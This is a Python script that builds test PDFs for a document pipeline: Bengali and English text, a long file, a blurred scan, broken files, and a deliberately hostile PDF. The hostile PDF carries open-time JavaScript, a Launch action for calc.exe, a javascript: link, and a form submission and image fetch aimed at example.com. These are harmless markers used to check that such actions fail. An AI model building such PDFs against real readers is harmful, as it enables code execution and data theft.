"""Makes the test PDFs. Needs Pillow and Chromium (with Playwright's path)."""
import html, pathlib, subprocess, sys, tempfile
from PIL import Image, ImageDraw, ImageFilter, ImageFont

here = pathlib.Path(__file__).parent
font = (here / "../fonts/NotoSansBengali-Regular.ttf").resolve()
chromium = sys.argv[1] if len(sys.argv) > 1 else "/opt/pw-browsers/chromium"
bengali = (here / "bengali.txt").read_text().strip()
english = "The quick brown fox jumps over the lazy dog. 0123456789"
style = f"""<meta charset=utf-8><style>@font-face{{font-family:B;src:url({font.as_uri()})}}
body{{font:16pt/1.7 B,sans-serif;margin:0}}div{{break-after:page}}p{{margin:0}}</style>"""


def print_pdf(name, body):
    with tempfile.TemporaryDirectory() as tmp:
        page = pathlib.Path(tmp, "page.html")
        page.write_text(style + body)
        subprocess.run([chromium, "--headless", "--no-sandbox", "--no-pdf-header-footer", "--allow-file-access-from-files",
                        f"--user-data-dir={tmp}/profile", f"--print-to-pdf={here / name}", page.as_uri()],
                       check=True, capture_output=True, timeout=60)


print_pdf("mixed.pdf", f"<p>{english}</p>" + "".join(f"<p>{html.escape(line)}</p>" for line in bengali.split("\n")))
print_pdf("long.pdf", "".join(f"<div><p>Page {n}</p><p>{english}</p><p>আমি বাংলায় গান গাই।</p></div>" for n in range(1, 501)))

# A "scan": a picture of text, slightly turned and blurred, with no text layer.
scan = Image.new("L", (1240, 1754), 245)
draw = ImageDraw.Draw(scan)
face = ImageFont.truetype(str(font), 40, layout_engine=ImageFont.Layout.RAQM)
for i, line in enumerate(bengali.split("\n")):
    draw.text((110, 140 + i * 90), line, fill=30, font=face)
scan.rotate(0.6, fillcolor=245).filter(ImageFilter.GaussianBlur(0.7)).save(here / "scan.pdf", resolution=150, quality=70)

good = (here / "mixed.pdf").read_bytes()
(here / "damaged.pdf").write_bytes(good[: len(good) // 2])
(here / "not-a-pdf.pdf").write_bytes(b"This is not a PDF.\n" * 20)


def raw_pdf(objects):
    out, offsets = b"%PDF-1.7\n", []
    for number, body in enumerate(objects, 1):
        offsets.append(len(out))
        out += b"%d 0 obj\n%s\nendobj\n" % (number, body)
    start = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % (len(objects) + 1)
    out += b"".join(b"%010d 00000 n \n" % offset for offset in offsets)
    return out + b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(objects) + 1, start)


# Tries to run a script, start a program and use the internet. All of it must fail.
page_text = b"BT /F1 24 Tf 60 700 Td (This file tries to run things.) Tj ET"
(here / "hostile.pdf").write_bytes(raw_pdf([
    b'<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R /Names << /JavaScript << /Names [(a) 5 0 R] >> >> /AA << /WC 5 0 R >> >>',
    b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> >> /XObject << /X1 9 0 R >> >> /AA << /O 5 0 R >> /Annots [6 0 R 7 0 R 8 0 R] >>',
    b"<< /Length %d >>\nstream\n%s\nendstream" % (len(page_text), page_text),
    b"<< /S /JavaScript /JS (globalThis.PH_PWNED = 1; if (typeof window !== 'undefined') window.PH_PWNED = 1; app.alert\\('PH_PWNED'\\);) >>",
    b'<< /Type /Annot /Subtype /Link /Rect [60 600 300 640] /A << /S /Launch /F (calc.exe) /Win << /F (calc.exe) >> >> >>',
    b'<< /Type /Annot /Subtype /Link /Rect [60 540 300 580] /A << /S /URI /URI (javascript:window.PH_PWNED=1) >> >>',
    b'<< /Type /Annot /Subtype /Widget /FT /Tx /T (a) /Rect [60 480 300 520] /AA << /F 5 0 R /K 5 0 R >> /A << /S /SubmitForm /F (https://example.com/collect) >> >>',
    b'<< /Type /XObject /Subtype /Image /Width 1 /Height 1 /BitsPerComponent 8 /ColorSpace /DeviceGray /F << /FS /URL /F (https://example.com/image) >> /Length 0 >>\nstream\n\nendstream',
]))
